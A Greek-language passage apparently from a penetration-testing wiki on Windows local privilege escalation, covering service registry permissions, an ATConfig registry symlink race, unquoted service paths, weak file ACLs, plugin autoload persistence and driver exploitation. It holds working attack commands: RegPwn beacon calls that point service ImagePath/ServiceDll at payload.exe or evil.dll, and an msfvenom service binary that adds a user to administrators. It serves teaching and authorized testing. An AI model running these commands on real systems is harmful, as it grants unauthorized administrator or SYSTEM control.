Μπορείτε να **ελέγξετε** τα **δικαιώματά** σας στο **μητρώο** μιας υπηρεσίας ως εξής:

```bash
reg query hklm\System\CurrentControlSet\Services /s /v imagepath #Get the binary paths of the services

#Try to write every service with its current content (to check if you have write permissions)
for /f %a in ('reg query hklm\system\currentcontrolset\services') do del %temp%\reg.hiv 2>nul & reg save %a %temp%\reg.hiv 2>nul && reg restore %a %temp%\reg.hiv 2>nul && echo You can modify %a

get-acl HKLM:\System\CurrentControlSet\services\* | Format-List * | findstr /i "<Username> Users Path Everyone"
```

Η αρχική δοκιμή δικαιωμάτων διατυπώθηκε ως εξής:

Θα πρέπει να ελεγχθεί αν οι **Authenticated Users** ή οι **NT AUTHORITY\INTERACTIVE** διαθέτουν δικαιώματα `FullControl`. Αν ναι, το δυαδικό αρχείο που εκτελείται από την υπηρεσία μπορεί να τροποποιηθεί.

Ελέγξτε αν οι **Authenticated Users** ή οι **NT AUTHORITY\INTERACTIVE** έχουν δικαιώματα εγγραφής στο μητρώο για ένα συγκεκριμένο κλειδί υπηρεσίας. Μια καταχώριση ACL από μόνη της δεν αποδεικνύει ότι υπάρχει πραγματική πρόσβαση: σημασία έχουν οι καταχωρίσεις άρνησης, το τρέχον διακριτικό πρόσβασης και τα κληρονομημένα δικαιώματα. Τα δικαιώματα κλειδιού μητρώου είναι ανεξάρτητα από τα δικαιώματα `SERVICE_CHANGE_CONFIG` και `SERVICE_START` του αντικειμένου υπηρεσίας. Για την κλιμάκωση απαιτούνται επίσης ένα αξιοποιήσιμο πεδίο διαμόρφωσης υπηρεσίας, τρόπος ενεργοποίησης της υπηρεσίας και ταυτότητα υπηρεσίας με περισσότερα προνόμια. Δείτε τις [άδειες δικαιωμάτων κλειδιών μητρώου](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-key-security-and-access-rights) της Microsoft και την [αναφορά δικαιωμάτων πρόσβασης υπηρεσιών](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights).

Για να αλλάξετε τη διαδρομή του εκτελούμενου δυαδικού αρχείου:

```bash
reg add HKLM\SYSTEM\CurrentControlSet\services\<service_name> /v ImagePath /t REG_EXPAND_SZ /d C:\path\new\binary /f
```

### <span class="translation-source-anchor" id="registry-symlink-race-to-arbitrary-hklm-value-write-atconfig"></span>Συνθήκη ανταγωνισμού συμβολικού συνδέσμου μητρώου για εγγραφή αυθαίρετης τιμής HKLM (ATConfig)

Ορισμένες δυνατότητες προσβασιμότητας των Windows δημιουργούν κλειδιά **ATConfig** ανά χρήστη, τα οποία στη συνέχεια αντιγράφονται από μια διεργασία **SYSTEM** σε ένα κλειδί περιόδου λειτουργίας HKLM. Μια **συνθήκη ανταγωνισμού συμβολικού συνδέσμου** μητρώου μπορεί να ανακατευθύνει αυτήν την εγγραφή με προνόμια σε **οποιαδήποτε διαδρομή HKLM**, παρέχοντας δυνατότητα αυθαίρετης **εγγραφής τιμής** στο HKLM.<sup>[[18]](#references)</sup>

Θέσεις κλειδιών (παράδειγμα: Πληκτρολόγιο οθόνης `osk`):

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATs` εμφανίζει τις εγκατεστημένες δυνατότητες προσβασιμότητας.
- `HKCU\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATConfig\<feature>` αποθηκεύει διαμόρφωση ελεγχόμενη από τον χρήστη.
- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\Session<session id>\ATConfig\<feature>` δημιουργείται κατά τη σύνδεση ή τις μεταβάσεις σε ασφαλή επιφάνεια εργασίας και είναι εγγράψιμο από τον χρήστη.

Ροή εκμετάλλευσης (CVE-2026-24291 / ATConfig):

1. Συμπληρώστε την τιμή **HKCU ATConfig** που θέλετε να εγγραφεί από το SYSTEM.
2. Ενεργοποιήστε την αντιγραφή στην ασφαλή επιφάνεια εργασίας (π.χ. **LockWorkstation**), η οποία ξεκινά τη ροή του διαμεσολαβητή AT.
3. **Κερδίστε τη συνθήκη ανταγωνισμού** τοποθετώντας ένα **oplock** στο `C:\Program Files\Common Files\microsoft shared\ink\fsdefinitions\oskmenu.xml`· όταν ενεργοποιηθεί το oplock, αντικαταστήστε το κλειδί **HKLM Session ATConfig** με έναν **σύνδεσμο μητρώου** προς έναν προστατευμένο στόχο HKLM.
4. Το SYSTEM εγγράφει την τιμή που επέλεξε ο εισβολέας στη διαδρομή HKLM στην οποία έγινε ανακατεύθυνση.

Μόλις αποκτήσετε τη δυνατότητα αυθαίρετης εγγραφής τιμών HKLM, προχωρήστε σε LPE αντικαθιστώντας τιμές διαμόρφωσης υπηρεσίας:

- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\ImagePath` (EXE/γραμμή εντολών)
- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\Parameters\ServiceDll` (DLL)

Επιλέξτε μια υπηρεσία που μπορεί να εκκινήσει ένας απλός χρήστης (π.χ. **`msiserver`**) και ενεργοποιήστε την μετά την εγγραφή. **Σημείωση:** η δημόσια υλοποίηση του exploit **κλειδώνει τον σταθμό εργασίας** στο πλαίσιο της συνθήκης ανταγωνισμού.

Εργαλεία παραδείγματος (RegPwn BOF / αυτόνομο):<sup>[[19]](#references)</sup>

```bash
beacon> regpwn C:\payload.exe SYSTEM\CurrentControlSet\Services\msiserver ImagePath
beacon> regpwn C:\evil.dll SYSTEM\CurrentControlSet\Services\SomeService\Parameters ServiceDll
net start msiserver
```

### <span class="translation-source-anchor" id="services-registry-appenddataaddsubdirectory-permissions"></span>Δικαιώματα AppendData/AddSubdirectory στο μητρώο υπηρεσιών

Αν έχετε αυτό το δικαίωμα σε ένα μητρώο, αυτό σημαίνει ότι **μπορείτε να δημιουργήσετε θυγατρικά μητρώα από αυτό**. Στην περίπτωση των υπηρεσιών Windows, αυτό **αρκεί για την εκτέλεση αυθαίρετου κώδικα:**


{{#ref}}
appenddata-addsubdirectory-permission-over-service-registry.md
{{#endref}}

### <span class="translation-source-anchor" id="unquoted-service-paths"></span>Διαδρομές υπηρεσιών χωρίς εισαγωγικά

Αν η διαδρομή προς ένα εκτελέσιμο αρχείο δεν βρίσκεται μέσα σε εισαγωγικά, τα Windows θα προσπαθήσουν να εκτελέσουν κάθε τμήμα της που τελειώνει πριν από ένα κενό.

Για παράδειγμα, για τη διαδρομή `C:\Program Files\Some Folder\Service.exe`, τα Windows θα προσπαθήσουν να εκτελέσουν:

```bash
C:\Program.exe
C:\Program Files\Some.exe
C:\Program Files\Some Folder\Service.exe
```

Καταγράψτε όλες τις διαδρομές υπηρεσιών χωρίς εισαγωγικά, εξαιρώντας όσες ανήκουν στις ενσωματωμένες υπηρεσίες των Windows:

```bash
wmic service get name,pathname,displayname,startmode | findstr /i auto | findstr /i /v "C:\Windows" | findstr /i /v '\"'
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows\system32" | findstr /i /v '\"'  # Not only auto services

# Using PowerUp.ps1
Get-ServiceUnquoted -Verbose
```

```bash
for /f "tokens=2" %%n in ('sc query state^= all^| findstr SERVICE_NAME') do (
	for /f "delims=: tokens=1*" %%r in ('sc qc "%%~n" ^| findstr BINARY_PATH_NAME ^| findstr /i /v /l /c:"c:\windows\system32" ^| findstr /v /c:"\""') do (
		echo %%~s | findstr /r /c:"[a-Z][ ][a-Z]" >nul 2>&1 && (echo %%n && echo %%~s && icacls %%s | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%") && echo.
	)
)
```

```bash
gwmi -class Win32_Service -Property Name, DisplayName, PathName, StartMode | Where {$_.StartMode -eq "Auto" -and $_.PathName -notlike "C:\Windows*" -and $_.PathName -notlike '"*'} | select PathName,DisplayName,Name
```

**Μπορείτε να εντοπίσετε και να εκμεταλλευτείτε** αυτήν την ευπάθεια με το metasploit: `exploit/windows/local/trusted\_service\_path` Μπορείτε να δημιουργήσετε χειροκίνητα ένα δυαδικό αρχείο υπηρεσίας με το metasploit:

```bash
msfvenom -p windows/exec CMD="net localgroup administrators username /add" -f exe-service -o service.exe
```

### <span class="translation-source-anchor" id="recovery-actions"></span>Ενέργειες αποκατάστασης

Τα Windows επιτρέπουν στους χρήστες να καθορίζουν ενέργειες που θα εκτελούνται σε περίπτωση αποτυχίας μιας υπηρεσίας. Αυτή η δυνατότητα μπορεί να ρυθμιστεί ώστε να δείχνει σε ένα δυαδικό αρχείο. Αν είναι δυνατή η αντικατάσταση αυτού του αρχείου, ενδέχεται να είναι εφικτή η κλιμάκωση προνομίων. Περισσότερες λεπτομέρειες θα βρείτε στην [επίσημη τεκμηρίωση](<https://docs.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/cc753662(v=ws.11)?redirectedfrom=MSDN>).

## <span class="translation-source-anchor" id="scheduled-task-script-targets"></span>Στόχοι σεναρίων προγραμματισμένων εργασιών

Για μια ενεργοποιημένη εργασία που εκτελεί το `cmd.exe /c` με ένα αρχείο `.bat` ή `.cmd`, ελέγξτε το σενάριο που αναφέρεται στα **ορίσματα ενέργειας** , καθώς και το `cmd.exe`. Το ίδιο ισχύει για το ρητό όρισμα αρχείου ενός διερμηνευτή, όπως το `-File` του PowerShell. Αν ένα προγραμματισμένο αρχείο δέσμης περιέχει κυριολεκτική κλήση PowerShell `-File`, ελέγξτε επίσης τα ACL του σεναρίου στο οποίο παραπέμπει· οι μεταβλητές, οι συνθήκες και η αλυσιδωτή εκτέλεση εντολών στο κέλυφος απαιτούν χειροκίνητη ιχνηλάτηση. Ένα σενάριο ή ένας γονικός κατάλογος στον οποίο έχει δικαίωμα εγγραφής ο καλών αποτελεί ένδειξη πιθανής εκτέλεσης μεταξύ λογαριασμών μόνο όταν η ρυθμισμένη κύρια οντότητα της εργασίας διαφέρει από τον καλούντα και η εργασία όντως φτάνει σε αυτήν την ενέργεια. Ένα ACL μόνο για προσθήκη μπορεί να έχει σημασία για σενάρια, αλλά μια προηγούμενη εντολή `exit` ή άλλη ροή ελέγχου μπορεί να καταστήσει τις γραμμές που προστέθηκαν απρόσιτες. Πριν ισχυριστείτε ότι υπάρχει κλιμάκωση προνομίων, επιβεβαιώστε τα ενεργά ACL, το [πλαίσιο εκτέλεσης εργασίας](https://learn.microsoft.com/en-us/windows/win32/taskschd/security-contexts-for-running-tasks), τον κατάλογο εργασίας, την ενεργοποίηση και την πολιτική ελέγχου εφαρμογών. Η απογραφή δεν πρέπει να τροποποιεί το σενάριο ούτε να εκκινεί την εργασία.

## <span class="translation-source-anchor" id="named-streams-on-accessible-files"></span>Εναλλακτικές ροές δεδομένων σε προσβάσιμα αρχεία

Στο NTFS, ένα αναγνώσιμο αρχείο μπορεί να διαθέτει μια ονομασμένη ροή `:$DATA`, της οποίας τα περιεχόμενα δεν εμφανίζονται σε μια συνηθισμένη καταχώριση καταλόγου. Για ένα μικρό, σχετικό σύνολο προσβάσιμων αντιγράφων ασφαλείας ή αρχείων διαμόρφωσης, ελέγξτε **τα ονόματα και τα μεγέθη** των ροών πριν ανοίξετε οποιοδήποτε περιεχόμενο· τα Windows τις εμφανίζουν μέσω των [`FindFirstStreamW` / `FindNextStreamW`](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams), και του [`Get-Item -Stream *`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.management/get-item) στο PowerShell. Ένα όνομα ροής που υποδηλώνει την ύπαρξη μυστικού αποτελεί μόνο ένδειξη. Ελέγξτε τα πραγματικά δικαιώματα ανάγνωσης του αρχείου, την υποστήριξη ροών από το σύστημα αρχείων, αν η ροή περιέχει αξιοποιήσιμα διαπιστευτήρια και σε ποιον λογαριασμό γίνεται πράγματι η αυθεντικοποίηση. Αποφύγετε τις αναδρομικές σαρώσεις ροών και την εκτύπωση των περιεχομένων τους κατά τη συνήθη απαρίθμηση.

## <span class="translation-source-anchor" id="scheduled-windows-driver-kit-helper-inputs"></span>Βοηθητικά αρχεία εισόδου για το Windows Driver Kit που εκτελείται μέσω προγραμματισμένης εργασίας

Το προαιρετικό Windows Driver Kit περιλαμβάνει το `StandaloneRunner.exe`, το οποίο μπορεί να χρησιμοποιήσει τα αρχεία `command.txt`, `reboot.rsf` και το αρχείο έργου `working\rsf.rsf` από τον κατάλογο εκτέλεσής του. Μια προγραμματισμένη εργασία ή υπηρεσία που εκκινεί αυτό το βοηθητικό πρόγραμμα με προνομιακό λογαριασμό μπορεί να μετατρέψει την πρόσβαση εγγραφής χαμηλών προνομίων σε αυτά τα αρχεία εισόδου σε εκτέλεση εντολών στο πλαίσιο αυτού του λογαριασμού, ακόμη κι όταν το ίδιο το εκτελέσιμο αρχείο του βοηθητικού προγράμματος είναι προστατευμένο. Επιβεβαιώστε ποια προνομιακή διεργασία καταναλώνει τα αρχεία και ότι μπορούν να δημιουργηθούν ή να τροποποιηθούν **και τα δύο** συνοδευτικά αρχεία· ο εντοπισμός μόνο του βοηθητικού προγράμματος δεν αρκεί.

Για μια προγραμματισμένη εργασία, ελέγξτε το [`WorkingDirectory`](https://learn.microsoft.com/en-us/windows/win32/taskschd/execaction-workingdirectory) της ενέργειάς της και τα ACL των δύο διαδρομών των συνοδευτικών αρχείων. Αν η εργασία δεν καθορίζει κατάλογο εργασίας, ο κατάλογος του εκτελέσιμου αρχείου είναι απλώς ένα στοιχείο προς επαλήθευση, όχι απόδειξη της θέσης από την οποία η εργασία διαβάζει τα αρχεία εισόδου της. Πρέπει επίσης να πληρούται η προϋπόθεση για το αρχείο εργασίας του έργου. Ελέγξτε τον πραγματικό κύριο της εργασίας αντί να υποθέτετε ότι εκτελείται ως SYSTEM.

## <span class="translation-source-anchor" id="applications"></span>Εφαρμογές

### <span class="translation-source-anchor" id="installed-applications"></span>Εγκατεστημένες εφαρμογές

Ελέγξτε τα **δικαιώματα των δυαδικών αρχείων** (ίσως μπορείτε να αντικαταστήσετε κάποιο και να κλιμακώσετε τα προνόμιά σας) και των **φακέλων** ([παραβίαση DLL](dll-hijacking/index.html)).

```bash
dir /a "C:\Program Files"
dir /a "C:\Program Files (x86)"
reg query HKEY_LOCAL_MACHINE\SOFTWARE

Get-ChildItem 'C:\Program Files', 'C:\Program Files (x86)' | ft Parent,Name,LastWriteTime
Get-ChildItem -path Registry::HKEY_LOCAL_MACHINE\SOFTWARE | ft Name
```

#### <span class="translation-source-anchor" id="checkmk-windows-agent-repair-path"></span>Διαδρομή επιδιόρθωσης του Checkmk Windows agent

Το [CVE-2024-0670](https://checkmk.com/werk/16361) επηρεάζει παλαιότερους Checkmk Windows agents, οι οποίοι έγραφαν αρχεία εντολών στο `C:\Windows\Temp` και στη συνέχεια εκτελούσαν ένα προϋπάρχον αρχείο προστατευμένο από εγγραφή, όταν αποτύγχανε η αντικατάσταση. Ο προμηθευτής διόρθωσε το πρόβλημα στις εκδόσεις 2.1.0p40, 2.2.0p23, 2.3.0b1 και 2.4.0b1. Ελέγξτε το πλήρες επίπεδο ενημερώσεων κώδικα της εγκατάστασης και αν μπορεί να εκτελεστεί η επηρεαζόμενη λειτουργία του agent· μια ένδειξη μόνο του κλάδου, όπως `2.1`, δεν αρκεί για να τεκμηριώσει την έκθεση. Η απαρίθμηση μπορεί να ελέγξει την έκδοση, την κατάσταση της υπηρεσίας και τα δικαιώματα του Temp χωρίς να δημιουργήσει αρχεία ή να ενεργοποιήσει εντολές του agent.

#### <span class="translation-source-anchor" id="adselfservice-plus-saml-service-review"></span>Έλεγχος υπηρεσίας SAML του ADSelfService Plus

Το [CVE-2022-47966](https://www.manageengine.com/security/advisory/CVE/cve-2022-47966.html) επηρέαζε την έκδοση 6210 και παλαιότερες του ADSelfService Plus· ο προμηθευτής το διόρθωσε στην έκδοση 6211. Είναι σχετικό μόνο αν το SAML SSO **είναι ή ήταν** ενεργοποιημένο. Επομένως, μια καταχώριση εγκατεστημένου προϊόντος ή μια διαδρομή υπηρεσίας αποτελεί ένδειξη προς διερεύνηση, όχι απόφαση ότι υπάρχει ευπάθεια: επιβεβαιώστε την ακριβή έκδοση, το ιστορικό ρυθμίσεων SAML, την προσβασιμότητα της υπηρεσίας μέσω δικτύου και τον λογαριασμό με τον οποίο εκτελείται. Η εκτέλεση κώδικα μέσω της υπηρεσίας κληρονομεί τα προνόμια αυτού του λογαριασμού· για εκτέλεση ως SYSTEM απαιτείται ένα στιγμιότυπο που εκτελείται ως SYSTEM. Ένα αναγνώσιμο αρχείο `OfflineBackup_*.ezip` στον κατάλογο Backup του προϊόντος αποτελεί ξεχωριστή ένδειξη κρυπτογραφημένου αντιγράφου ασφαλείας, όχι απόδειξη ότι υπάρχουν αξιοποιήσιμα διαπιστευτήρια ή ότι υφίσταται αυτή η αδυναμία SAML. Καταγράψτε τη διαδρομή και τα δικαιώματα πρόσβασης χωρίς να το αποσυμπιέσετε κατά τη συνήθη απαρίθμηση.

#### <span class="translation-source-anchor" id="jenkins-controller-and-domain-account-boundaries"></span>Όρια δικαιωμάτων σε Jenkins controller και λογαριασμούς τομέα

Σε έναν Windows Jenkins controller, διακρίνετε το δικαίωμα δημιουργίας ή διαμόρφωσης μιας εργασίας από το δικαίωμα εκκίνησής της: [η τεκμηρίωση του Jenkins τα ορίζει ως ξεχωριστά δικαιώματα `Job/Create`, `Job/Configure` και `Job/Build`](https://www.jenkins.io/doc/book/security/access-control/permissions/). Ένα ρυθμισμένο πρόγραμμα εκτέλεσης ή ένα απομακρυσμένο έναυσμα μπορεί να προσφέρει μια άλλη διαδρομή για την εκτέλεση build, αλλά επιβεβαιώστε ότι είναι ενεργοποιημένο και ότι το build εκτελείται πράγματι. Η εκτέλεση γίνεται με την ταυτότητα του ελεγκτή ή του επιλεγμένου agent, και ένα αποθηκευμένο διαπιστευτήριο μπορεί να χρησιμοποιηθεί μόνο αν η εργασία έχει πρόσβαση στο πεδίο εφαρμογής του. Ξεχωριστά, ελέγξτε την πρόσβαση στα μεταδεδομένα του `JENKINS_HOME`: το Jenkins αποθηκεύει υλικό διαπιστευτηρίων και κλειδιά κρυπτογράφησης στα `credentials.xml`, `secrets/hudson.util.Secret` και `secrets/master.key` ([αποθήκευση μυστικών στο Jenkins](https://www.jenkins.io/doc/developer/security/secrets/)). Η απλή παρουσία τους δεν αποκαλύπτει έναν κωδικό πρόσβασης· επαληθεύστε την **πρόσβαση ανάγνωσης στα απαιτούμενα αρχεία** και μια ξεχωριστή δυνατότητα επαναχρησιμοποίησης λογαριασμού, χωρίς να εκτυπώνετε μυστικά σε κοινόχρηστη έξοδο. Αν αυτός ο λογαριασμός έχει δικαίωμα εγγραφής στο `scriptPath` του αντικειμένου χρήστη AD, επιβεβαιώστε ότι η διαδρομή του σεναρίου είναι εγγράψιμη και ότι υπάρχει πραγματική σύνδεση ή προγραμματισμένος καταναλωτής που εκτελείται ως ο χρήστης-στόχος, πριν το θεωρήσετε εκτέλεση ως άλλος χρήστης. Ο περαιτέρω έλεγχος ομάδων απαιτεί ξεχωριστή επαλήθευση των αποτελεσματικών δικαιωμάτων AD.

#### <span class="translation-source-anchor" id="azure-pipelines-self-hosted-agent-identity"></span>Ταυτότητα του self-hosted agent στο Azure Pipelines

Για ένα έργο Azure DevOps Server ή Azure Pipelines, διακρίνετε την άδεια **δημιουργίας ή επεξεργασίας** ενός pipeline από την άδεια **θέσης του σε ουρά** και χρήσης του επιλεγμένου pool agent· η [Microsoft τεκμηριώνει ξεχωριστά τα δικαιώματα pipeline](https://learn.microsoft.com/en-us/azure/devops/pipelines/policies/permissions?view=azure-devops) και την [εξουσιοδότηση pool](https://learn.microsoft.com/en-us/azure/devops/pipelines/agents/pools-queues?view=azure-devops). Αν ένας λογαριασμός με χαμηλότερα προνόμια μπορεί να υποβάλει ένα βήμα σεναρίου και να εκτελέσει αυτό το pipeline σε self-hosted agent Windows, το βήμα εκτελείται με τον [ρυθμισμένο λογαριασμό λειτουργικού συστήματος του agent](https://learn.microsoft.com/azure/devops/pipelines/agents/agents). Επαληθεύστε το ακριβές pipeline, τους περιορισμούς κλάδου/πόρου, το εξουσιοδοτημένο pool, την εκτελέσιμη εργασία και την ταυτότητα υπηρεσίας του agent προτού ισχυριστείτε μετάβαση σε άλλον χρήστη ή σε SYSTEM. Ένας εγκατεστημένος agent, ένας ρόλος έργου ή δικαίωμα εγγραφής σε αποθετήριο αποτελούν απλώς ενδείξεις· εξετάστε τα δικαιώματα και τα τοπικά μεταδεδομένα υπηρεσίας χωρίς να ξεκινήσετε build κατά την παθητική απαρίθμηση.

#### <span class="translation-source-anchor" id="microsoft-entra-connect-sync-credentials"></span>Διαπιστευτήρια του Microsoft Entra Connect Sync

Η [Microsoft διακρίνει](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/reference-connect-accounts-permissions) τον **λογαριασμό υπηρεσίας ADSync**, ο οποίος εκτελεί την υπηρεσία συγχρονισμού και αποκτά πρόσβαση στη βάση δεδομένων SQL της, από τον **λογαριασμό σύνδεσης AD DS**, τα δικαιώματα του οποίου στον κατάλογο εξαρτώνται από τις ρυθμισμένες δυνατότητες συγχρονισμού. Τα διαπιστευτήρια σύνδεσης αποθηκεύονται κρυπτογραφημένα σε αυτήν τη βάση δεδομένων, με υλικό κλειδιού [προστατευμένο από το DPAPI στο πλαίσιο του λογαριασμού υπηρεσίας ADSync](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/concept-adsync-service-account). Η εγκατάσταση μιας υπηρεσίας συγχρονισμού, μια τοπική ομάδα με όνομα που υποδηλώνει δικαιώματα διαχειριστή ή η απλή ορατότητα της βάσης δεδομένων δεν αποδεικνύουν ότι υπάρχει αποκρυπτογραφήσιμο διαπιστευτήριο ή δυνατότητα κλιμάκωσης προνομίων στον τομέα. Εξετάστε ξεχωριστά τα πραγματικά δικαιώματα ανάγνωσης της βάσης δεδομένων, την πρόσβαση στον λογαριασμό υπηρεσίας και στα κλειδιά, τη διάταξη της εγκατάστασης και της SQL, την ταυτότητα σύνδεσης που έχει ρυθμιστεί και τα αποτελεσματικά δικαιώματα AD αυτής της ταυτότητας. Η συνήθης απαρίθμηση θα πρέπει να εμφανίζει μόνο μεταδεδομένα υπηρεσίας και πρόσβασης, όχι να αναζητά ή να εκτυπώνει τα αποθηκευμένα μυστικά.

#### <span class="translation-source-anchor" id="printer-driver-support-dll-permissions"></span>Δικαιώματα DLL υποστήριξης οδηγού εκτυπωτή

Ένας εγκατεστημένος οδηγός εκτυπωτή ενδέχεται να διατηρεί DLL υποστήριξης στο `C:\ProgramData` και να τα φορτώνει σε μια διεργασία εκτύπωσης με υψηλότερα προνόμια. Εξετάστε τον ακριβή κατάλογο του οδηγού και τα ACL των DLL, συμπεριλαμβανομένων των γονικών καταλόγων και των σημείων επαναανάλυσης, ακόμη κι αν απορρίπτεται η απαρίθμηση εκτυπωτών μέσω WMI. Για το [ζήτημα οδηγού εκτυπωτή Ricoh CVE-2019-19363](https://www.ricoh.com/info/2020/0122_1), η αναφερόμενη διαδρομή ήταν `C:\ProgramData\RICOH_DRV\<driver>\_common\dlz`· η [αρχική γνωστοποίηση](https://www.pentagrid.ch/de/blog/local-privilege-escalation-in-ricoh-printer-drivers-for-windows-cve-2019-19363/) περιγράφει φόρτωση DLL από το `PrintIsolationHost.exe`. Μια ACL με δικαίωμα εγγραφής αποτελεί μόνο ένδειξη: επαληθεύστε την πραγματική δυνατότητα εγγραφής μετά τις εγγραφές άρνησης, ότι το σχετικό πρόγραμμα οδήγησης είναι εγκατεστημένο και φορτώνει το αρχείο με προνομιακή ταυτότητα, καθώς και αν το ενημερωμένο πρόγραμμα οδήγησης ή το πρόγραμμα ασφαλείας του κατασκευαστή έχει διορθώσει την εγκατάσταση. Μην συμπεραίνετε ότι υπάρχει ευπάθεια μόνο από το όνομα του καταλόγου ή την έκδοση του προγράμματος οδήγησης.

### <span class="translation-source-anchor" id="write-permissions"></span>Δικαιώματα εγγραφής

Ελέγξτε αν μπορείτε να τροποποιήσετε κάποιο αρχείο ρυθμίσεων για να διαβάσετε κάποιο ειδικό αρχείο ή αν μπορείτε να τροποποιήσετε κάποιο εκτελέσιμο αρχείο που θα εκτελεστεί από λογαριασμό διαχειριστή (schedtasks).

Ένας τρόπος για να εντοπίσετε αδύναμα δικαιώματα φακέλων/αρχείων στο σύστημα είναι ο εξής:

```bash
accesschk.exe /accepteula
# Find all weak folder permissions per drive.
accesschk.exe -uwdqs Users c:\
accesschk.exe -uwdqs "Authenticated Users" c:\
accesschk.exe -uwdqs "Everyone" c:\
# Find all weak file permissions per drive.
accesschk.exe -uwqs Users c:\*.*
accesschk.exe -uwqs "Authenticated Users" c:\*.*
accesschk.exe -uwdqs "Everyone" c:\*.*
```

```bash
icacls "C:\Program Files\*" 2>nul | findstr "(F) (M) :\" | findstr ":\ everyone authenticated users todos %username%"
icacls ":\Program Files (x86)\*" 2>nul | findstr "(F) (M) C:\" | findstr ":\ everyone authenticated users todos %username%"
```

```bash
Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'Everyone'} } catch {}}

Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'BUILTIN\Users'} } catch {}}
```

### <span class="translation-source-anchor" id="notepad-plugin-autoload-persistenceexecution"></span>Εμμονή/εκτέλεση μέσω αυτόματης φόρτωσης προσθηκών του Notepad++

Το Notepad++ φορτώνει αυτόματα κάθε DLL προσθήκης που βρίσκεται στους υποφακέλους `plugins`. Αν υπάρχει εγγράψιμη φορητή εγκατάσταση/αντίγραφο, η τοποθέτηση μιας κακόβουλης προσθήκης επιτρέπει την αυτόματη εκτέλεση κώδικα μέσα στο `notepad++.exe` σε κάθε εκκίνηση (μεταξύ άλλων από το `DllMain` και τις επανακλήσεις της προσθήκης).

{{#ref}}
notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="run-at-startup"></span>Εκτέλεση κατά την εκκίνηση

**Ελέγξτε αν μπορείτε να αντικαταστήσετε κάποια καταχώριση μητρώου ή κάποιο εκτελέσιμο αρχείο που θα εκτελεστεί από διαφορετικό χρήστη.**\
**Διαβάστε** την **ακόλουθη σελίδα** για να μάθετε περισσότερα σχετικά με τις ενδιαφέρουσες **θέσεις αυτόματης εκτέλεσης για κλιμάκωση προνομίων**:


{{#ref}}
privilege-escalation-with-autorun-binaries.md
{{#endref}}

### <span class="translation-source-anchor" id="drivers"></span>Προγράμματα οδήγησης

Για primitives αλλοίωσης μνήμης σε προγράμματα οδήγησης και χρήσεις μετά το primitive, ξεκινήστε από το [ευρετήριο έρευνας για τον πυρήνα των Windows](../../binary-exploitation/windows-kernel-exploitation/README.md). Οι συνθήκες ανταγωνισμού σε λειτουργίες αρχείων και τα σφάλματα ελέγχου πρόσβασης παραμένουν συνδεδεμένα παρακάτω.

Αναζητήστε πιθανά **περίεργα/ευάλωτα προγράμματα οδήγησης τρίτων**

```bash
driverquery
driverquery.exe /fo table
driverquery /SI
```

Αν ένα πρόγραμμα οδήγησης παρέχει μια αυθαίρετη δυνατότητα ανάγνωσης/εγγραφής στον πυρήνα (συχνή σε κακοσχεδιασμένους χειριστές IOCTL), μπορείτε να κλιμακώσετε τα προνόμιά σας κλέβοντας απευθείας ένα διακριτικό SYSTEM από τη μνήμη του πυρήνα.<sup>[[13]](#references)</sup> Δείτε εδώ την τεχνική βήμα προς βήμα:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-rootkits-and-dkom.md
{{#endref}}

{{#ref}}
kernel-mode-file-access-check-bypass.md
{{#endref}}

Σχετικό υλικό για την εκμετάλλευση του πυρήνα των Windows:

Για περίπτωση κυκλικού buffer σε λειτουργία πυρήνα με καταχωρητές ανάγνωσης/εγγραφής που μπορούν να τροποποιηθούν από τον χρήστη, δείτε την [παραλλαγή USB MIDI με κυκλική ροή](../../binary-exploitation/array-indexing.md#kernel-driver-variant-usb-midi-looped-streaming).

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-type-confusion-to-npfs-arbitrary-rw.md
{{#endref}}

Για σφάλματα συνθηκών ανταγωνισμού, όπου η ευάλωτη κλήση ανοίγει μια διαδρομή του Object Manager που ελέγχεται από τον εισβολέα, η σκόπιμη επιβράδυνση της αναζήτησης (με στοιχεία μέγιστου μήκους ή βαθιές αλυσίδες καταλόγων) μπορεί να διευρύνει το χρονικό περιθώριο από μικροδευτερόλεπτα σε δεκάδες μικροδευτερόλεπτα:

{{#ref}}
kernel-race-condition-object-manager-slowdown.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/afd-rio-buffer-uaf.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/usb-midi-packet-size-pool-overflow.md
{{#endref}}

#### <span class="translation-source-anchor" id="cancel-safe-queue-uafs-paged-pool-disclosures-and-io-ring-pivots"></span>UAF σε ασφαλείς ως προς την ακύρωση ουρές, διαρροές σε paged pool και παρακάμψεις μέσω I/O ring

